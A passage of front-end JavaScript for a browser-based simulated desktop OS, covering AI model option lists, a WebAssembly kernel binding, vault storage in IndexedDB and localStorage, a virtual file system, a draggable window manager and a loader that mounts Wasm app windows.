      { v: 'gpt-6-astra', label: 'GPT-6 Astra' },
      { v: 'gpt-6-sol', label: 'GPT-6 Sol' },
      { v: 'gpt-6-luna', label: 'GPT-6 Luna' },
      { v: 'gpt-5.6-sol', label: 'GPT-5.6 Sol' },
      { v: 'gpt-5.6-terra', label: 'GPT-5.6 Terra' },
      { v: 'gpt-5.6-luna', label: 'GPT-5.6 Luna' },
    ],
    'cli:gemini': [
      { v: '', label: 'Default (Gemini CLI)' },
      { v: 'auto', label: 'Auto (Gemini 3.1 Pro / 3.8 Flash)' },
      { v: 'gemini-3.1-pro-preview', label: 'Gemini 3.1 Pro Preview' },
      { v: 'gemini-3.8-flash', label: 'Gemini 3.8 Flash' },
      { v: 'gemini-3.5-flash-lite', label: 'Gemini 3.5 Flash-Lite' },
      { v: 'gemini-3-flash-preview', label: 'Gemini 3 Flash Preview' },
      { v: 'gemini-2.5-pro', label: 'Gemini 2.5 Pro' },
    ],
    gemini: [
      { v: 'gemini-3.1-pro-preview', label: 'Gemini 3.1 Pro Preview' },
      { v: 'gemini-3.8-flash', label: 'Gemini 3.8 Flash' },
      { v: 'gemini-3.5-flash-lite', label: 'Gemini 3.5 Flash-Lite' },
      { v: 'gemini-3-flash-preview', label: 'Gemini 3 Flash Preview' },
      { v: 'gemini-2.5-pro', label: 'Gemini 2.5 Pro' },
    ],
    openai: [
      { v: 'gpt-6.3-astra', label: 'GPT-6.3 Astra' },
      { v: 'gpt-6.2-astra', label: 'GPT-6.2 Astra' },
      { v: 'gpt-6.2-sol', label: 'GPT-6.2 Sol' },
      { v: 'gpt-6.1-sol', label: 'GPT-6.1 Sol' },
      { v: 'gpt-6-sol', label: 'GPT-6 Sol' },
      { v: 'gpt-5.6-sol', label: 'GPT-5.6 Sol' },
    ],
    anthropic: [
      { v: 'claude-opus-5-6', label: 'Claude Opus 5.6' },
      { v: 'claude-sonnet-5-6', label: 'Claude Sonnet 5.6' },
      { v: 'claude-fable-5-2', label: 'Claude Fable 5.2' },
      { v: 'claude-opus-5-5', label: 'Claude Opus 5.5' },
      { v: 'claude-sonnet-5-5', label: 'Claude Sonnet 5.5' },
      { v: 'claude-haiku-5-5', label: 'Claude Haiku 5.5' },
    ],
  };
  const AI_EFFORTS = {
    'cli:claude': [
      { v: '', label: 'Default' },
      { v: 'low', label: 'Low' },
      { v: 'medium', label: 'Medium' },
      { v: 'high', label: 'High' },
      { v: 'max', label: 'Max' },
    ],
    'cli:codex': [
      { v: '', label: 'Default' },
      { v: 'low', label: 'Low' },
      { v: 'medium', label: 'Medium' },
      { v: 'high', label: 'High' },
      { v: 'xhigh', label: 'Extra High (xhigh)' },
    ],
    'cli:gemini': [{ v: '', label: 'Default' }],
    default: [{ v: '', label: 'Default' }],
  };

  // Rolling 90-sample resource telemetry for Resource Monitor live graphs
  const resHistory = []; // { frameMs, totalUs, fps, pmm, audioPeak }

  const windows = new Map();
  let topZ = 20;
  let focusedWinId = '';

  const slots = [0, 1, 2, 3].map(idx => ({
    idx, state: 0, prio: 3 - idx, budgetUs: 4000,
    appId: '', unit: '', label: 'Empty', icon: '◇', bgAudio: false,
    source: '', abiVer: 2, w: 256, h: 256,
    mod: null, inst: null, fn: null,
    stPtr: 0, fbPtr: 0, auPtr: 0,
    fbU8: null, stU8: null, stU64: null, auI32: null, img: null, ctx: null,
    gpuEnabled: true, gpuRenderer: null, gpuModeLabel: 'GPU',
    sfxPrev: { score: 0, lives: 3, dmg: 0, sfx: 0, lasers: 0, rem: 40 },
    tick: 0n, execUs: 0, wcet: 0, certDigest: '', lastRet: 0n,
    paramA: 96n, paramB: 128n,
    mouse: { x: 128, y: 128, down: 0 },
    loading: false, winId: '',
  }));

  const ipcRoutes = [
    { ep: 0, active: false, src: 0, dst: 1, token: 0n, lastVal: 0n, count: 0 },
    { ep: 1, active: false, src: 2, dst: 3, token: 0n, lastVal: 0n, count: 0 },
  ];

  // ---- Pure-.jots jot_os_desk.wasm Attachment ------------------------------------------------------------------
  function attachDeskKernel(inst) {
    const x = inst.exports;
    const ptr = n => x['region.' + n].value;
    const deskV = new BigUint64Array(x.memory.buffer, Number(ptr('Desk')), 1024);
    const pmmV = new BigUint64Array(x.memory.buffer, Number(ptr('Pmm')), 4);
    const memV = new Uint8Array(x.memory.buffer, Number(ptr('Mem')), 262144);
    dk = {
      call: (cmd, a0 = 0, a1 = 0, a2 = 0) => BigInt.asUintN(64, x.jot_entry(
        BigInt(cmd), BigInt(a0), BigInt(a1), BigInt(a2),
        ptr('Sched'), ptr('Caps'), ptr('Ipc'), ptr('Pmm'), ptr('Frames'), ptr('Desk'), ptr('Mem')
      )),
      word: i => deskV[i],
      num: i => Number(deskV[i]),
      pmmBitmap: () => pmmV[0],
      writeVaultPayload: bytes => {
        const n = Math.min(bytes.length, 131072);
        memV.set(bytes.subarray(0, n), 0);
        return n;
      },
      readSha256Hex: () => Array.from(memV.subarray(131072, 131072 + 32), b => b.toString(16).padStart(2, '0')).join(''),
      writeSha256Hex: hexStr => {
        const clean = String(hexStr || '').trim().toLowerCase();
        if (!/^[0-9a-f]{64}$/.test(clean)) return false;
        for (let i = 0; i < 32; i++) memV[131072 + i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
        return true;
      },
      readLog: () => {
        const total = Number(deskV[DW.logLines]);
        const count = Math.min(total, 128);
        const lines = [];
        for (let i = total - count; i < total; i++) {
          const at = 196608 + (i & 127) * 128;
          let end = at;
          while (end < at + 128 && memV[end] !== 0) end++;
          if (end > at) lines.push(dec.decode(memV.subarray(at, end)));
        }
        return { total, lines };
      },
    };
  }

  // ---- IndexedDB + localStorage Vault Storage ------------------------------------------------------------------
  function openVaultDb() {
    return new Promise((resolve, reject) => {
      if (typeof indexedDB === 'undefined') return reject(new Error('no indexedDB'));
      const req = indexedDB.open(VAULT_IDB_NAME, 1);
      req.onupgradeneeded = () => {
        const db = req.result;
        if (!db.objectStoreNames.contains(VAULT_IDB_STORE)) db.createObjectStore(VAULT_IDB_STORE);
      };
      req.onsuccess = () => resolve(req.result);
      req.onerror = () => reject(req.error || new Error('idb error'));
    });
  }

  async function storagePutVault(record) {
    try { localStorage.setItem(VAULT_LS_KEY, JSON.stringify(record)); } catch {}
    try {
      const db = await openVaultDb();
      await new Promise((res, rej) => {
        const tx = db.transaction(VAULT_IDB_STORE, 'readwrite');
        tx.objectStore(VAULT_IDB_STORE).put(record, 'latest');
        tx.oncomplete = res; tx.onerror = () => rej(tx.error);
      });
      db.close();
    } catch {}
  }

  async function storageGetVault() {
    try {
      const db = await openVaultDb();
      const rec = await new Promise((res, rej) => {
        const tx = db.transaction(VAULT_IDB_STORE, 'readonly');
        const r = tx.objectStore(VAULT_IDB_STORE).get('latest');
        r.onsuccess = () => res(r.result || null); r.onerror = () => rej(r.error);
      });
      db.close();
      if (rec && typeof rec.payload === 'string' && typeof rec.sha256 === 'string') return rec;
    } catch {}
    try {
      const raw = localStorage.getItem(VAULT_LS_KEY);
      if (raw) {
        const p = JSON.parse(raw);
        if (p && typeof p.payload === 'string' && typeof p.sha256 === 'string') return p;
      }
    } catch {}
    return null;
  }

  async function storageClearVault() {
    try { localStorage.removeItem(VAULT_LS_KEY); } catch {}
    try {
      const db = await openVaultDb();
      await new Promise(res => {
        const tx = db.transaction(VAULT_IDB_STORE, 'readwrite');
        tx.objectStore(VAULT_IDB_STORE).delete('latest');
        tx.oncomplete = res; tx.onerror = res;
      });
      db.close();
    } catch {}
  }

  // ---- Persistent Virtual File System (/home/...) --------------------------------------------------------------
  function normPath(p, cwd = '/home') {
    let raw = String(p || '').trim();
    if (!raw) return cwd;
    if (!raw.startsWith('/')) raw = cwd.replace(/\/+$/, '') + '/' + raw;
    const parts = [];
    for (const seg of raw.split('/')) {
      if (!seg || seg === '.') continue;
      if (seg === '..') parts.pop();
      else parts.push(seg);
    }
    return '/' + parts.join('/');
  }

  const customDirs = new Set(['/home', '/home/Desktop', '/home/Documents', '/home/Downloads', '/home/Apps']);

  function vfsDirs() {
    const set = new Set(customDirs);
    for (const k of Object.keys(vfs)) {
      const parts = k.split('/').filter(Boolean);
      let cur = '';
      for (let i = 0; i < parts.length - 1; i++) { cur += '/' + parts[i]; set.add(cur); }
    }
    return Array.from(set).sort();
  }

  function vfsMkdir(dir) {
    const np = normPath(dir, '/home');
    customDirs.add(np);
    renderFilesWindow();
    renderDesktopIcons();
    return np;
  }

  function vfsList(dir) {
    const base = normPath(dir || '/home', '/home').replace(/\/+$/, '') || '/';
    const prefix = base === '/' ? '/' : base + '/';
    const dirs = new Set();
    const files = [];
    for (const d of vfsDirs()) {
      if (d.startsWith(prefix)) {
        const rest = d.slice(prefix.length);
        if (rest && !rest.includes('/')) dirs.add(rest);
      }
    }
    for (const k of Object.keys(vfs).sort()) {
      if (k.startsWith(prefix)) {
        const rest = k.slice(prefix.length);
        if (rest && !rest.includes('/')) files.push({ name: rest, path: k, bytes: vfs[k].length });
      }
    }
    return { dir: base, dirs: Array.from(dirs).sort(), files };
  }

  function vfsRead(p) {
    const np = normPath(p, '/home');
    return Object.prototype.hasOwnProperty.call(vfs, np) ? vfs[np] : null;
  }

  function vfsWrite(p, content) {
    const np = normPath(p, '/home');
    vfs[np] = String(content ?? '');
    renderFilesWindow();
    renderDesktopIcons();
    return np;
  }

  function vfsDelete(p) {
    const np = normPath(p, '/home');
    if (Object.prototype.hasOwnProperty.call(vfs, np)) {
      delete vfs[np];
      renderFilesWindow();
      renderDesktopIcons();
      return true;
    }
    return false;
  }

  // ---- Notification Toast & Theme Control ----------------------------------------------------------------------
  let notifyTimer = 0;
  function notify(msg, cls = '') {
    const el = $('os-toast');
    if (el) {
      el.textContent = msg;
      el.className = 'os-toast show ' + cls;
      clearTimeout(notifyTimer);
      notifyTimer = setTimeout(() => { el.className = 'os-toast ' + cls; }, cls === 'bad' ? 5000 : 3200);
    }
    const st = $('desk-status');
    if (st) { st.textContent = msg; st.className = 'desk-banner-msg ' + cls; }
  }

  function setTheme(name) {
    const t = THEMES.includes(name) ? name : 'obsidian';
    currentTheme = t;
    osSettings.theme = t;
    const root = $('view-desk');
    if (root) root.dataset.theme = t;
    if (windows.has('settings')) renderSettingsWindow();
    return t;
  }

  function updateOsChromeLocale() {
    if (typeof document !== 'undefined' && document.documentElement) {
      document.documentElement.lang = osSettings.lang === 'ja' ? 'ja' : 'en';
    }
    const setMenuLabel = (id, key) => {
      const btn = $(id);
      if (!btn) return;
      const sp = btn.querySelector('span');
      if (sp) sp.textContent = tr(key);
    };
    setMenuLabel('os-menu-settings', 'menuSettings');
    setMenuLabel('os-menu-monitor', 'menuMonitor');
    setMenuLabel('os-menu-devices', 'menuDevices');
    setMenuLabel('os-menu-grid', 'menuGrid');
    setMenuLabel('os-menu-save', 'menuSave');
    setMenuLabel('os-menu-shutdown', 'menuShutdown');
    const spotBtn = $('os-bar-spot');
    if (spotBtn) {
      const sp = spotBtn.querySelector('span');
      if (sp) sp.textContent = tr('barSearch');
    }
    const spotIn = $('os-spot-in');
    if (spotIn) spotIn.placeholder = tr('spotPlaceholder');
    const sw = windows.get('settings');
    if (sw) {
      sw.title = tr('settingsTitle');
      const nm = sw.el.querySelector('.win-name');
      if (nm) nm.textContent = sw.title;
      renderTaskStrip();
    }
    renderRail();
  }

  function applyOsSettings(persist = true) {
    const t = THEMES.includes(osSettings.theme) ? osSettings.theme : 'obsidian';
    osSettings.theme = t;
    currentTheme = t;
    const wall = ['grid', 'dots', 'aurora', 'solid'].includes(osSettings.wallpaper) ? osSettings.wallpaper : 'grid';
    osSettings.wallpaper = wall;
    const sc = [92, 100, 110].includes(Number(osSettings.uiScale)) ? Number(osSettings.uiScale) : 100;
    osSettings.uiScale = sc;
    const root = $('view-desk');
    if (root) {
      root.dataset.theme = t;
      root.dataset.wallpaper = wall;
      root.dataset.scale = String(sc);
      root.dataset.reduceMotion = osSettings.reduceMotion ? '1' : '0';
    }
    updateOsChromeLocale();
    updateClock();
    refreshWasmControlBars();
    if (windows.has('ai')) renderPackagesTab();
    if (windows.has('settings')) renderSettingsWindow();
    if (persist && osSettings.autoSaveVault && dk && initialized) {
      saveVault(true).catch(() => {});
    }
  }

  // ---- Right-Click Context Menu Engine -------------------------------------------------------------------------
  function hideContextMenu() {
    const m = $('os-ctx');
    if (m) m.hidden = true;
  }

  function showContextMenu(x, y, items) {
    const m = $('os-ctx');
    if (!m || !items.length) return;
    m.replaceChildren(...items.map(it => {
      if (it.sep) return document.createElement('hr');
      const b = document.createElement('button');
      b.type = 'button';
      b.className = 'ctx-item' + (it.danger ? ' danger' : '');
      const icHtml = it.uiIcon ? icUi(it.uiIcon, 14) : (it.icon ? '<span class="ctx-glyph">' + it.icon + '</span>' : '');
      b.innerHTML = '<span class="ctx-lbl">' + icHtml + '<span>' + it.label + '</span></span>' + (it.hint ? '<kbd>' + it.hint + '</kbd>' : '');
      b.onclick = e => { e.stopPropagation(); hideContextMenu(); if (it.action) it.action(); };
      return b;
    }));
    m.hidden = false;
    const mw = m.offsetWidth || 220, mh = m.offsetHeight || 240;
    const left = Math.max(8, Math.min(window.innerWidth - mw - 8, x));
    const top = Math.max(8, Math.min(window.innerHeight - mh - 46, y));
    m.style.left = left + 'px';
    m.style.top = top + 'px';
  }

  function desktopContextItems() {
    return [
      { uiIcon: 'file-md', label: tr('ctxNewNote'), action: () => { const p = vfsWrite('/home/Desktop/Note_' + (Object.keys(vfs).length + 1) + '.md', '# New Note\n\n'); openNotesWindow(p); } },
      { uiIcon: 'zap', label: tr('ctxNewJots'), action: () => { const n = Object.keys(vfs).filter(k => k.endsWith('.jots')).length + 1; const p = vfsWrite('/home/Desktop/MyApp_' + n + '.jots', JOTS_STARTER_TEMPLATE.replace(/hello_wave/g, 'my_app_' + n)); openNotesWindow(p); } },
      { uiIcon: 'folder-plus', label: tr('ctxNewFolder'), action: () => { vfsMkdir('/home/Desktop/Folder_' + (vfsDirs().length + 1)); } },
      { uiIcon: 'download', label: tr('ctxImport'), action: () => importLocalFilesToVfs('/home/Desktop') },
      { sep: true },
      { uiIcon: 'settings', label: tr('ctxSettings'), action: () => openApp('settings') },
      { uiIcon: 'terminal', label: tr('ctxTerm'), hint: 'Shell', action: () => openApp('terminal') },
      { uiIcon: 'sparkles', label: tr('ctxAi'), action: () => openApp('ai') },
      { uiIcon: 'activity', label: tr('ctxMonitor'), action: () => openApp('monitor') },
      { uiIcon: 'cpu', label: tr('ctxDevices'), action: () => openApp('devices') },
      { sep: true },
      { uiIcon: 'grid', label: tr('ctxGrid'), action: () => arrangeWindows('grid') },
      { uiIcon: 'layers', label: tr('ctxCascade'), action: () => arrangeWindows('cascade') },
      { uiIcon: 'sun', label: tr('ctxTheme') + ' (' + currentTheme + ')', action: () => { const next = THEMES[(THEMES.indexOf(currentTheme) + 1) % THEMES.length]; setTheme(next); applyOsSettings(true); notify('Theme: ' + next, 'ok'); } },
      { sep: true },
      { uiIcon: 'lock', label: tr('ctxSave'), action: () => saveVault(false) },
    ];
  }

  function importLocalFilesToVfs(targetDir = '/home/Documents') {
    if (!sys()) return;
    sys().pickLocalFiles(async files => {
      if (!files.length) return;
      for (const f of files) vfsWrite(normPath(f.name, targetDir), f.text);
      await saveVault(true);
      notify('Imported ' + files.length + ' file(s) from Local PC into ' + targetDir, 'ok');
    });
  }

  // ---- Original Geometric Window Manager (Drag, Resize, Snap, Tile, Cascade, Minimize/Max/Close) ---------------
  function arrangeWindows(mode = 'grid') {
    const stage = $('os-stage');
    if (!stage) return;
    const vis = Array.from(windows.values()).filter(w => !w.minimized);
    if (!vis.length) return;
    const sw = Math.max(700, stage.clientWidth - 20);
    const sh = Math.max(460, stage.clientHeight - 20);
    if (mode === 'cascade') {
      vis.forEach((w, i) => {
        w.maximized = false;
        w.x = 18 + i * 32; w.y = 14 + i * 28;
        w.el.style.left = w.x + 'px'; w.el.style.top = w.y + 'px';
        focusWindow(w.id);
      });
      return;
    }
    const cols = vis.length <= 1 ? 1 : (vis.length <= 4 ? 2 : 3);
    const rows = Math.ceil(vis.length / cols);
    const cw = Math.floor((sw - (cols + 1) * 10) / cols);
    const ch = Math.floor((sh - (rows + 1) * 10) / rows);
    vis.forEach((w, i) => {
      const c = i % cols, r = Math.floor(i / cols);
      w.maximized = false;
      w.x = 10 + c * (cw + 10);
      w.y = 10 + r * (ch + 10);
      w.w = Math.max(280, cw);
      w.h = Math.max(220, ch);
      w.el.style.left = w.x + 'px'; w.el.style.top = w.y + 'px';
      w.el.style.width = w.w + 'px'; w.el.style.height = w.h + 'px';
    });
  }

  function snapWindow(winId, side) {
    const win = windows.get(winId), stage = $('os-stage');
    if (!win || !stage) return;
    const sw = stage.clientWidth || 1200, sh = stage.clientHeight || 700;
    win.maximized = false;
    win.y = 8;
    win.h = Math.max(260, sh - 16);
    win.w = Math.max(300, Math.floor((sw - 24) / 2));
    win.x = side === 'right' ? Math.floor(sw / 2) + 4 : 8;
    win.el.style.left = win.x + 'px'; win.el.style.top = win.y + 'px';
    win.el.style.width = win.w + 'px'; win.el.style.height = win.h + 'px';
    focusWindow(winId);
  }

  function createOrFocusWindow(opts) {
    const existing = windows.get(opts.id);
    if (existing) {
      existing.minimized = false;
      existing.el.hidden = false;
      focusWindow(opts.id);
      renderTaskStrip();
      return existing;
    }
    const stage = $('os-stage');
    if (!stage) return null;
    const sw = Math.max(760, stage.clientWidth || 1180);
    const sh = Math.max(480, stage.clientHeight || 680);
    const cascade = (windows.size % 6) * 26;
    const w = Math.min(opts.w || 420, sw - 24);
    const h = Math.min(opts.h || 400, sh - 24);
    const x = typeof opts.x === 'number' ? opts.x : Math.min(sw - w - 12, 24 + cascade);
    const y = typeof opts.y === 'number' ? opts.y : Math.min(sh - h - 12, 16 + cascade);

    const el = document.createElement('section');
    el.className = 'jot-win' + (opts.kind === 'wasm' ? ' wasm-win' : '');
    el.id = 'os-win-' + opts.id;
    el.style.left = x + 'px'; el.style.top = y + 'px';
    el.style.width = w + 'px'; el.style.height = h + 'px';
    el.style.zIndex = String(++topZ);

    const safeTag = opts.kind === 'wasm'
      ? '<button type="button" class="win-safe-tag" title="Mathematically verified safe & crash-proof. Click to auto-optimize with AI.">' + icUi('shield-ok', 11) + '<span>Proven Safe</span></button>'
      : '';

    el.innerHTML =
      '<div class="jot-win-bar">' +
        '<div class="jot-win-id"><span class="win-glyph">' + icApp(opts.appId || opts.id, 17) + '</span><b class="win-name"></b>' + safeTag + '</div>' +
        '<div class="jot-win-ctrls">' +
          '<button type="button" class="wc" data-w="min" title="Minimize">' + icUi('min', 12) + '</button>' +
          '<button type="button" class="wc" data-w="max" title="Maximize / Restore">' + icUi('max', 11) + '</button>' +
          '<button type="button" class="wc wc-x" data-w="close" title="Close">' + icUi('close', 12) + '</button>' +
        '</div>' +
      '</div>' +
      '<div class="jot-win-body"></div>' +
      '<div class="jot-win-edge e-r" data-edge="r" aria-hidden="true"></div>' +
      '<div class="jot-win-edge e-l" data-edge="l" aria-hidden="true"></div>' +
      '<div class="jot-win-edge e-b" data-edge="b" aria-hidden="true"></div>' +
      '<div class="jot-win-edge e-bl" data-edge="bl" aria-hidden="true"></div>' +
      '<div class="jot-win-resize" data-edge="br" aria-hidden="true"></div>';

    el.querySelector('.win-name').textContent = opts.title || opts.id;
    stage.appendChild(el);

    const win = {
      id: opts.id, appId: opts.appId || opts.id, kind: opts.kind || 'native',
      slotIdx: typeof opts.slotIdx === 'number' ? opts.slotIdx : -1,
      title: opts.title || opts.id, icon: opts.icon || '◇',
      x, y, w, h, z: topZ, minimized: false, maximized: false, prevRect: null,
      el, bodyEl: el.querySelector('.jot-win-body'),
    };
    windows.set(win.id, win);

    el.onpointerdown = () => focusWindow(win.id);
    el.querySelector('[data-w="close"]').onclick = e => { e.stopPropagation(); closeWindow(win.id); };
    el.querySelector('[data-w="min"]').onclick = e => { e.stopPropagation(); minimizeWindow(win.id); };
    el.querySelector('[data-w="max"]').onclick = e => { e.stopPropagation(); toggleMaximizeWindow(win.id); };
    const safeBtn = el.querySelector('.win-safe-tag');
    if (safeBtn) safeBtn.onclick = e => { e.stopPropagation(); if (win.slotIdx >= 0) optimizeSlotWithAi(win.slotIdx); };

    const bar = el.querySelector('.jot-win-bar');
    bar.oncontextmenu = ev => {
      ev.preventDefault(); ev.stopPropagation();
      const items = [
        { icon: '◧', label: 'Snap Left', action: () => snapWindow(win.id, 'left') },
        { icon: '◨', label: 'Snap Right', action: () => snapWindow(win.id, 'right') },
        { icon: '▢', label: win.maximized ? 'Restore Size' : 'Maximize', action: () => toggleMaximizeWindow(win.id) },
        { icon: '−', label: 'Minimize', action: () => minimizeWindow(win.id) },
      ];
      if (win.kind === 'wasm' && win.slotIdx >= 0) {
        items.push({ sep: true }, { icon: '⚡', label: 'Auto-Optimize with AI', action: () => optimizeSlotWithAi(win.slotIdx) });
      }
      items.push({ sep: true }, { icon: '×', label: 'Close Window', danger: true, action: () => closeWindow(win.id) });
      showContextMenu(ev.clientX, ev.clientY, items);
    };
    bar.onpointerdown = ev => {
      if (ev.button !== 0 || ev.target.closest('button, select, input')) return;
      ev.preventDefault();
      focusWindow(win.id);
      if (win.maximized) return;
      document.body.classList.add('os-dragging');
      try { bar.setPointerCapture(ev.pointerId); } catch {}
      const sx = ev.clientX, sy = ev.clientY, ox = win.x, oy = win.y;
      const onMove = mv => {
        const sw2 = stage.clientWidth || 1180, sh2 = stage.clientHeight || 680;
        win.x = Math.max(-win.w + 90, Math.min(sw2 - 90, ox + (mv.clientX - sx)));
        win.y = Math.max(0, Math.min(sh2 - 44, oy + (mv.clientY - sy)));
        el.style.left = win.x + 'px'; el.style.top = win.y + 'px';
      };
      const onDone = () => {
        document.body.classList.remove('os-dragging');
        window.removeEventListener('pointermove', onMove);
        window.removeEventListener('pointerup', onDone);
        window.removeEventListener('pointercancel', onDone);
      };
      window.addEventListener('pointermove', onMove);
      window.addEventListener('pointerup', onDone);
      window.addEventListener('pointercancel', onDone);
    };
    bar.ondblclick = ev => { if (!ev.target.closest('button')) toggleMaximizeWindow(win.id); };

    const bindResizeHandle = handle => {
      const edge = handle.dataset.edge || 'br';
      handle.onpointerdown = ev => {
        if (ev.button !== 0) return;
        ev.preventDefault();
        ev.stopPropagation();
        focusWindow(win.id);
        if (win.maximized) return;
        document.body.classList.add('os-dragging');
        try { handle.setPointerCapture(ev.pointerId); } catch {}
        const rect = el.getBoundingClientRect();
        const sx = ev.clientX, sy = ev.clientY;
        const ox = win.x, ow = rect.width || win.w, oh = rect.height || win.h;
        const onMove = mv => {
          const dx = mv.clientX - sx, dy = mv.clientY - sy;
          if (edge === 'r' || edge === 'br') {
            win.w = Math.max(280, Math.round(ow + dx));
            el.style.width = win.w + 'px';
          }
          if (edge === 'l' || edge === 'bl') {
            const nw = Math.max(280, Math.round(ow - dx));
            win.x = Math.round(ox + (ow - nw));
            win.w = nw;
            el.style.left = win.x + 'px';
            el.style.width = win.w + 'px';
          }
          if (edge === 'b' || edge === 'br' || edge === 'bl') {
            win.h = Math.max(220, Math.round(oh + dy));
            el.style.height = win.h + 'px';
          }
        };
        const onDone = () => {
          document.body.classList.remove('os-dragging');
          window.removeEventListener('pointermove', onMove);
          window.removeEventListener('pointerup', onDone);
          window.removeEventListener('pointercancel', onDone);
        };
        window.addEventListener('pointermove', onMove);
        window.addEventListener('pointerup', onDone);
        window.addEventListener('pointercancel', onDone);
      };
    };
    el.querySelectorAll('.jot-win-resize, .jot-win-edge').forEach(bindResizeHandle);

    focusWindow(win.id);
    renderRail();
    renderTaskStrip();
    return win;
  }

  function focusWindow(winId) {
    const win = windows.get(winId);
    if (!win) return;
    focusedWinId = winId;
    win.z = ++topZ;
    win.el.style.zIndex = String(win.z);
    for (const w of windows.values()) w.el.classList.toggle('focused', w.id === winId);
    if (win.kind === 'wasm' && win.slotIdx >= 0) focusSlot(win.slotIdx);
    renderTaskStrip();
  }

  function minimizeWindow(winId) {
    const win = windows.get(winId);
    if (!win) return;
    win.minimized = true;
    win.el.hidden = true;
    renderTaskStrip();
  }

  function toggleMaximizeWindow(winId) {
    const win = windows.get(winId), stage = $('os-stage');
    if (!win || !stage) return;
    if (!win.maximized) {
      win.prevRect = { x: win.x, y: win.y, w: win.w, h: win.h };
      win.maximized = true;
      win.x = 6; win.y = 6;
      win.w = Math.max(400, stage.clientWidth - 12);
      win.h = Math.max(300, stage.clientHeight - 12);
    } else if (win.prevRect) {
      Object.assign(win, win.prevRect);
      win.maximized = false;
    }
    win.el.style.left = win.x + 'px'; win.el.style.top = win.y + 'px';
    win.el.style.width = win.w + 'px'; win.el.style.height = win.h + 'px';
  }

  function closeWindow(winId) {
    const win = windows.get(winId);
    if (!win) return;
    if (win.kind === 'wasm' && win.slotIdx >= 0) closeSlot(win.slotIdx);
    win.el.remove();
    windows.delete(winId);
    if (focusedWinId === winId) {
      const top = Array.from(windows.values()).filter(w => !w.minimized).sort((a, b) => b.z - a.z)[0];
      if (top) focusWindow(top.id);
    }
    renderRail();
    renderTaskStrip();
  }

  // ---- Verified Wasm App Slot Loader ---------------------------------------------------------------------------
  function registerAppInLibrary(entry) {
    if (!entry || !entry.id || !entry.source) return;
    appLibrary.set(entry.id, {
      id: entry.id, label: entry.label || entry.unit || entry.id,
      icon: entry.icon || '✦', unit: entry.unit || entry.id,
      source: entry.source, abiVer: entry.abiVer || 2,
      certDigest: entry.certDigest || '', wcet: entry.wcet || 0,
      builtin: !!entry.builtin, bgAudio: !!entry.bgAudio,
    });
    renderRail();
    renderMonitorWindow();
  }

  async function fetchBuiltinSource(id) {
    if (builtinSourceCache.has(id)) return builtinSourceCache.get(id);
    const meta = WASM_BUILTIN.find(a => a.id === id);
    if (!meta) throw new Error('unknown app ' + id);
    const r = await fetch(meta.path);
    if (!r.ok) throw new Error(meta.path + ': HTTP ' + r.status);
    const src = await r.text();
    builtinSourceCache.set(id, src);
    registerAppInLibrary({ id: meta.id, label: meta.label, icon: meta.icon, unit: 'app_os_' + meta.id, source: src, abiVer: 2, builtin: true, bgAudio: meta.bgAudio });
    return src;
  }

  function mountWasmWindow(slotIdx, layout = {}) {
    const s = slots[slotIdx];
    const winId = 'wasm-' + slotIdx;
    const meta = WASM_BUILTIN.find(a => a.id === s.appId);
    const win = createOrFocusWindow({
      id: winId, appId: s.appId, kind: 'wasm', slotIdx,
      title: s.label, icon: s.icon || (meta ? meta.icon : '✦'),
      w: layout.w || (meta ? meta.w : 344), h: layout.h || (meta ? meta.h : 404),
      x: layout.x, y: layout.y,
    });
    s.winId = winId;
    win.title = s.label;
    win.appId = s.appId;
    win.el.querySelector('.win-name').textContent = s.label;
    if (!win.bodyEl.querySelector('canvas')) {
      win.bodyEl.innerHTML =
        '<div class="wasm-win-wrap">' +
          '<div class="wasm-stage-box">' +
            '<canvas id="desk-gl-' + slotIdx + '" class="wasm-gl-cv"></canvas>' +
            '<canvas id="desk-hud-' + slotIdx + '" class="wasm-hud-cv"></canvas>' +
            '<canvas id="desk-cv-' + slotIdx + '" width="' + s.w + '" height="' + s.h + '" hidden></canvas>' +
            '<div class="wasm-paused-ov" id="desk-pause-ov-' + slotIdx + '" hidden>⏸ PAUSED — Click Resume</div>' +
            '<div class="wasm-ctrl-ov" id="desk-ctrl-ov-' + slotIdx + '" hidden>' +
              '<div class="wasm-ctrl-card">' +
                '<b>🎮 Controls &amp; Verification</b>' +
                '<div id="desk-ctrl-body-' + slotIdx + '" class="xs-note"></div>' +
                '<button type="button" class="primary xs" data-act="ctrl-close">Close</button>' +
              '</div>' +
            '</div>' +
          '</div>' +
          '<div class="wasm-ctrl-bar" id="desk-ctrl-bar-' + slotIdx + '" title="Game / App Controls"></div>' +
          '<div class="wasm-win-foot">' +
            '<span id="desk-win-meta-' + slotIdx + '" class="dim wasm-win-meta">60 FPS · 1 us</span>' +
            '<div class="wasm-foot-btns">' +
              '<button type="button" class="xs wasm-gpu-pill ic-btn" data-act="gpu" title="Toggle Hardware WebGL2 GPU HDR Renderer vs Raw CPU Software Framebuffer">' + icUi('zap', 12) + '<span>GPU</span></button>' +
              '<button type="button" class="ghost xs ic-btn" data-act="controls" title="Show detailed Keyboard / Mouse / Gamepad controls &amp; verification">' + icUi('gamepad', 13) + '<span>Keys</span></button>' +
              '<button type="button" class="ghost xs ic-btn" data-act="source" title="Inspect & edit verified .jots source in Editor">' + icUi('code', 13) + '</button>' +
              '<button type="button" class="ghost xs ic-btn" data-act="restart" title="Restart app from initial state">' + icUi('rotate-ccw', 12) + '</button>' +
              '<button type="button" class="ghost xs ic-btn" data-act="pause">' + icUi('pause', 11) + '<span>Pause</span></button>' +
              '<button type="button" class="xs ic-btn" data-act="opt" title="Ask connected AI to optimize this running app">' + icUi('sparkles', 12) + '</button>' +
            '</div>' +
          '</div>' +
        '</div>';
      const glCv = win.bodyEl.querySelector('#desk-gl-' + slotIdx);
      const hudCv = win.bodyEl.querySelector('#desk-hud-' + slotIdx);
      const cv = win.bodyEl.querySelector('#desk-cv-' + slotIdx);
      const gpuBtn = win.bodyEl.querySelector('[data-act="gpu"]');

      if (window.jotGpuGfx && window.jotGpuGfx.createGpuRenderer) {
        s.gpuRenderer = window.jotGpuGfx.createGpuRenderer(glCv, hudCv);
      }
      s.gpuEnabled = !!osSettings.gpuDefault;
      const syncGpuVis = () => {
        const useGpu = !!(s.gpuEnabled && s.gpuRenderer);
        glCv.hidden = !useGpu;
        hudCv.hidden = !useGpu;
        cv.hidden = useGpu;
        if (gpuBtn) {
          gpuBtn.innerHTML = useGpu ? (icUi('zap', 12) + '<span>GPU</span>') : '<span>CPU</span>';
          gpuBtn.classList.toggle('cpu-mode', !useGpu);
        }
      };
      s._syncGpuVis = syncGpuVis;
      syncGpuVis();
